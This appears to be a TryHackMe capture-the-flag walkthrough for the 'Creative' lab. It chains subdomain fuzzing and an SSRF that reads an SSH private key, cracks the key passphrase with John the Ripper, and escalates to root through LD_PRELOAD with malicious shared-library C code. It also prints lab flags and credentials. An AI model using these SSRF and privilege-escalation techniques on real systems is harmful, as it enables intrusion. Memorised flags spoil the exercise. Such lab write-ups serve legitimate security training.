# THM-Creative CTF Tryhackme
# THM-Creative

***Author: NIKITA PANWAR***

### Scenario

Exploit a vulnerable web application and some misconfigurations to gain root privileges.

---

# Section 1: Reconnaissance & Enumeration

## What is Reconnaissance?

Reconnaissance is the first phase where you gather information about the target. You discover services, applications, hidden directories, and potential entry points. This phase determines what attack vectors are available to you.

In this challenge, reconnaissance involves:

- Port scanning to find open services
- Directory enumeration to find hidden paths
- Subdomain enumeration to find hidden virtual hosts
- Service fingerprinting to identify applications

---

## Step 1: Network Scanning with Nmap

### What You're Doing

You're scanning the target machine to identify which ports are open and what services are running on them.

### Run This Command

```
nmap -sV 10.48.182.140

```

### What Happens

Nmap probes all ports and identifies the services running on them. This takes about 30-40 seconds to complete.

### What You'll See

```
Nmap scan report for 10.48.182.140
Host is up (0.11s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
80/tcp open  http    nginx 1.18.0 (Ubuntu)

```

### What This Means

Two services are exposed:

- **Port 22 - SSH:** OpenSSH 8.2p1 for remote shell access
- **Port 80 - HTTP:** nginx 1.18.0 web server

The web server (port 80) is your primary target for initial access. Let's enumerate what's running on it.

---

## Step 2: Domain Configuration

### What You're Doing

The HTTP service is likely hosting a web application. Web applications are often accessed via domain names rather than IP addresses. You need to configure your `/etc/hosts` file to resolve the domain name to the target IP.

### Run This Command

```
sudo nano /etc/hosts

```

### What to Do

Add this line to the file:

```
10.48.182.140  creative.thm

```

This tells your system: "When I try to access creative.thm, resolve it to 10.48.182.140"

Save and exit (Ctrl+X, then Y, then Enter).

### Why This Matters

Many web applications check the `Host` header to identify which domain is being accessed. By properly resolving the domain, you ensure the application responds as intended.

---

## Step 3: Directory Enumeration with Gobuster

### What You're Doing

The web server is running, but you don't know what paths are available. Directory enumeration (also called path enumeration) discovers hidden directories and files by testing common names against the server.

### Run This Command

```
gobuster dir -u http://creative.thm/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

```

**Breaking down this command:**

- `gobuster dir` = perform directory enumeration
- `u http://creative.thm/` = target URL
- `w [wordlist]` = use this wordlist of common directory names

### What You'll See

```
===============================================================
Gobuster v3.6
[+] Url:                     http://creative.thm/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                directory-list-2.3-medium.txt
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/assets               (Status: 301) [Size: 178]

```

You found the `/assets` directory. This likely contains static files like images, CSS, or JavaScript.

### Understanding the Results

- **Status: 301** = Redirect (the directory exists)
- **Size: 178** = Response size in bytes

The `/assets` directory is the only public directory found. This suggests the application is fairly locked down.

---

## Step 4: Subdomain Enumeration with FFUF

### What You're Doing

The main domain (`creative.thm`) didn't reveal much. However, web applications often use subdomains for different purposes. For example, `admin.creative.thm`, `api.creative.thm`, `beta.creative.thm`, etc. You're going to brute-force possible subdomains.

### Subdomain Enumeration Explained

Virtual hosts (subdomains) work by having the web server check the `Host` header of the HTTP request. Different Host headers can serve completely different applications from the same IP address.

For example:

- `creative.thm` Host header → serves the main website
- `beta.creative.thm` Host header → serves a beta application
- Both pointing to the same IP address!

### Run This Command

```
ffuf -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
-u http://creative.thm/ \
-H "Host: FUZZ.creative.thm" \
-fs 178

```

**Breaking down this command:**

- `ffuf` = fuzzing tool for brute-forcing parameters
- `w [wordlist]` = test these potential subdomain names
- `u http://creative.thm/` = base URL (doesn't matter, we're fuzzing the Host header)
- `H "Host: FUZZ.creative.thm"` = fuzz the Host header with subdomain names
- `fs 178` = filter out responses that are 178 bytes (the default page size)

### How This Works

FFUF tests each subdomain name:

- Host: aaaa.creative.thm → Response size: 178 (ignored)
- Host: aaab.creative.thm → Response size: 178 (ignored)
- Host: admin.creative.thm → Response size: 178 (ignored)
- ...
- Host: beta.creative.thm → Response size: 1234 (FOUND! Different size)

### What You'll See

```
beta                    [Status: 200, Size: ...]
```

**Found subdomain: `beta.creative.thm`**

### Add the Subdomain to /etc/hosts

```
sudo nano /etc/hosts
```

Add this line:

```
10.48.182.140  beta.creative.thm
```

Now you can access the beta application at `http://beta.creative.thm/`

### Why This Is Important

The `beta.creative.thm` subdomain likely hosts a different application with different functionality. Hidden subdomains are often less protected than the main site.

---

## Step 5: Internal Service Discovery

### What You're Doing

You've found the `beta.creative.thm` subdomain. When you access it, you discover that it accepts a URL parameter in POST requests. This functionality is designed to fetch external URLs.

**Security implication:** An application that fetches URLs could be vulnerable to Server-Side Request Forgery (SSRF). You can abuse this to probe internal services that aren't exposed to the internet.

### Understanding SSRF

Normally, you (the attacker) can't access internal services running on `localhost` because you're outside the network. But if the server fetches URLs for you, you can ask it to fetch internal services and send you the response.

### Run This Command

First, create a ports wordlist. In your terminal:

```
echo "80
22
3000
3306
5432
6379
8000
8080
8443
9000
1337" > ports.txt
```

Now fuzz internal ports:

```
ffuf -w ports.txt \
-u http://beta.creative.thm \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-d 'url=http%3A%2F%2Flocalhost:FUZZ' \
-fs 13
```

**Breaking down this command:**

- `ffuf` = fuzzing tool
- `w ports.txt` = test these port numbers
- `u http://beta.creative.thm` = target URL
- `X POST` = use POST request method
- `H "Content-Type: ..."` = set the content type header
- `d 'url=http://localhost:FUZZ'` = POST data with fuzzed port
- `fs 13` = filter out responses of 13 bytes (error responses)

### What Happens

FFUF sends POST requests like:

```
POST /
Content-Type: application/x-www-form-urlencoded

url=http://localhost:80
```

The server fetches `http://localhost:80` and sends you the response. FFUF tests all ports in your wordlist.

### What You'll See

```
1337                    [Status: 200, Size: 1143, Words: 40, Lines: 33]

```

**Found internal service on port 1337!**

A service is running on `localhost:1337`. This is a port not exposed to the internet, but accessible internally.

### Accessing the Internal Service

use your browser to visit the beta site and submit http://127.0.0.1:1337/home/saad/.ssh/id_rsa as the URL parameter. The application will fetch it for you and display the response.

You should see files listed, including a sensitive file like an SSH private key (`id_rsa`).

---

# Section 2: Initial Access

## What is Initial Access?

Initial access means getting your first foothold on the target system. You've gathered information (reconnaissance). Now you're going to use that information to break in and get a shell on the system.

---

## Step 6: Using the SSH Private Key

Copy and paste the SSH key from the web and make it as SSH key in your local machine as `id_rsa`.

### Set Proper Permissions

SSH private keys must have restricted permissions (600 = read/write for owner only):

```
chmod 600 id_rsa
```

### View the Key

```
cat id_rsa
```

You should see something like:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,XXXXXXXXXX

MIIE...encrypted data...
-----END RSA PRIVATE KEY-----

```

**Important:** The key is encrypted. The `Proc-Type: 4,ENCRYPTED` line indicates a passphrase is protecting it.

---

## Step 7: SSH Login Attempt

### What You're Doing

Before cracking the passphrase, let's try logging in with the key to see what user account it belongs to.

### Run This Command

```
ssh -i id_rsa saad@10.48.182.140
```

**Breaking down:**

- `i id_rsa` = use this private key
- `saad@` = connect as the user "saad" (you discovered this user from the key files)

### What Happens

The SSH server prompts you for the key's passphrase:

```
Enter passphrase for key 'id_rsa':
```

You don't know the passphrase yet, so the connection fails. You need to crack it.

---

## Step 8: Cracking the SSH Key Passphrase

### What You're Doing

The SSH private key is encrypted with a passphrase. You're going to use John the Ripper (a password cracking tool) to brute-force the passphrase by testing it against a wordlist.

### Convert the Key to Crackable Format

John the Ripper needs a specific format. Convert the SSH key:

```
ssh2john id_rsa > id_rsa.hash
```

This creates a hash file that John can crack.

### View the Hash

```
cat id_rsa.hash
```

You'll see something like:

```
id_rsa:$sshkey$1*1*sha1*2048*...long hash...

```

This is the encrypted key in a format John understands.

### Crack the Passphrase

```
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

**Breaking down:**

- `john` = John the Ripper password cracker
- `-wordlist=rockyou.txt` = test passwords from this wordlist
- `id_rsa.hash` = the hash file to crack

### What Happens

John starts testing passwords:

```
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key encryption [RSA 4096 PBKDF2-SHA1 AES])
Press 'q' or Ctrl-C to abort, almost any other key for status
sweetness         (id_rsa)
1 password hash cracked, 0 left

```

**Found passphrase: `sweetness`**

### Why This Works

The passphrase was weak (a common English word found in the `rockyou.txt` wordlist). The administrator should have used a strong passphrase combining uppercase, lowercase, numbers, and symbols.

---

## Step 9: SSH Login with Cracked Passphrase

### What You're Doing

Now that you have the passphrase, you can unlock the SSH key and log into the system.

### Run This Command

```
ssh -i id_rsa saad@10.48.182.140

```

### What Happens

SSH prompts for the passphrase:

```
Enter passphrase for key 'id_rsa': sweetness

```

Type: `sweetness`

### After Successful Login

```
Welcome to Ubuntu 20.04.5 LTS (GNU/Linux 5.15.0-1021-aws x86_64)
...
saad@creative:~$

```

**Congratulations!** You're now logged in as the user `saad` with a shell prompt.

---

## Step 10: Capturing the User Flag

### What You're Doing

Now that you have user access, you can find the user flag—proof that you've successfully compromised the system.

### Read the User Flag

```
saad@creative:~$ cat user.txt
```

You see:

```
9a1ce90a7653d74ab98630b47b8b4a84
```

**User flag captured: `9a1ce90a7653d74ab98630b47b8b4a84`**

But you still need the root flag, which requires privilege escalation.

---

# Section 3: Privilege Escalation

## What is Privilege Escalation?

Privilege escalation means upgrading from a regular user (`saad`) to the system administrator (`root`). The root user can read any file, modify any file, and have complete control over the system.

There are many privilege escalation techniques:

- Exploiting software vulnerabilities
- Misconfigured sudo permissions
- Weak file permissions
- Kernel exploits
- Custom applications with setuid bit

In this case, we'll exploit a misconfiguration in sudo permissions combined with environment variable injection.

---

## Step 11: Checking Sudo Permissions

### What You're Doing

The first thing you check when escalating privileges is what commands the current user can run as root using sudo.

So you can read the bash.history and get the user Saad's password .

```
saad@ip-10-48-182-140:~$ cat .bash_history 
whoami
pwd
ls -al
ls
cd ..
sudo -l
echo "saad:MyStrongestPasswordYet$4291" > creds.txt

```

### Run This Command

```
saad@creative:~$ sudo -l
```

### What You'll See

```
Matching Defaults entries for saad on ip-10-48-182-140:
    env_keep+=LD_PRELOAD

User saad may run the following commands on ip-10-48-182-140:
    (root) /usr/bin/ping

```

### What This Means

Two critical things:

**1. env_keep+=LD_PRELOAD**

- Normally, sudo resets environment variables for security
- This misconfiguration preserves the `LD_PRELOAD` environment variable
- `LD_PRELOAD` allows you to inject a custom shared library into any program

**2. (root) /usr/bin/ping**

- The user `saad` can run `/usr/bin/ping` as root
- No password is required
- `ping` is a dynamically linked binary (depends on system libraries)

### The Vulnerability

Combining these two creates a critical privilege escalation:

1. You can run `ping` as root
2. You can inject a custom library via `LD_PRELOAD`
3. When `ping` runs, it will load your malicious library as root
4. Your library's code will execute with root privileges

---

## Step 12: Creating a Malicious Shared Library

### What You're Doing

You're going to create a C program that will be compiled into a shared library (`.so` file). When this library is loaded, it will spawn a root shell.

### Create the C File

On your attacking machine (not on the target), create a file called `shell.c`:

```
cat > shell.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void preload() {
    unsetenv("LD_PRELOAD");
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

```

### Understanding This Code

```c
__attribute__((constructor))
void preload() {

```

The `constructor` attribute means this function runs automatically when the library is loaded, before the main program starts.

```c
    unsetenv("LD_PRELOAD");

```

Remove `LD_PRELOAD` from the environment to prevent infinite loops or issues.

```c
    setuid(0);
    setgid(0);

```

Set the user ID and group ID to 0 (root). This function works because the program running (ping) is owned by root and has the capability to change UIDs.

```c
    system("/bin/bash -p");

```

Execute a bash shell. The `-p` flag means "privileged mode" which preserves root privileges even in an interactive shell.

---

## Step 13: Compiling the Shared Library

### What You're Doing

You're compiling the C code into a shared library that can be injected via `LD_PRELOAD`.

### Run This Command

On your attacking machine:

```
gcc -shared -fPIC -o shell.so shell.c

```

**Breaking down:**

- `gcc` = C compiler
- `shared` = create a shared library (.so file)
- `fPIC` = Position Independent Code (required for shared libraries)
- `o shell.so` = output file name
- `shell.c` = input C file

### What You Get

A file called `shell.so` is created. This is your malicious library.

### 

---

## Step 14: Exploiting LD_PRELOAD with Ping

### What You're Doing

Now you have:

1. The malicious library (`shell.so`) on the target system
2. The ability to run `ping` as root via sudo
3. The ability to set `LD_PRELOAD` via the misconfigured sudo

You're going to combine these to execute your malicious code as root.

### Verify Library Location

First, ensure the `shell.so` file is in your home directory:

```
saad@creative:~$ ls -la shell.so
-rw-r------ 1 saad saad 12345 Dec 30 01:30 shell.so

```

### Run the Exploit

Execute this command:

```
saad@creative:~$ sudo LD_PRELOAD=./shell.so /usr/bin/ping -c 1 127.0.0.1

```

**Breaking down:**

- `sudo` = run the following command as root
- `LD_PRELOAD=./shell.so` = inject our malicious library
- `/usr/bin/ping` = the program that will load our library
- `c 1 127.0.0.1` = ping localhost once (dummy argument to make ping run)

### What Happens

1. Sudo runs ping as root
2. Before ping starts, the system loads libraries specified in `LD_PRELOAD`
3. Your `shell.so` is loaded as root
4. The constructor function runs immediately
5. The constructor sets uid/gid to 0 (root) and executes `/bin/bash -p`
6. A root shell appears

### What You'll See

```
# whoami
root
# id
uid=0(root) gid=0(root) groups=0(root)

```

**Success!** You now have a root shell.

---

## Step 15: Capturing the Root Flag

### What You're Doing

With root access, you can now read the root flag from the `/root` directory.

### Navigate to Root Directory

```
# cd /root

```

### List Contents

```
# ls -la

```

You should see `root.txt`.

### Read the Root Flag

```
# cat root.txt

```

You see something like:

```
992bfd94b90da48634aed182aae7b99f
```

**Root flag captured!**
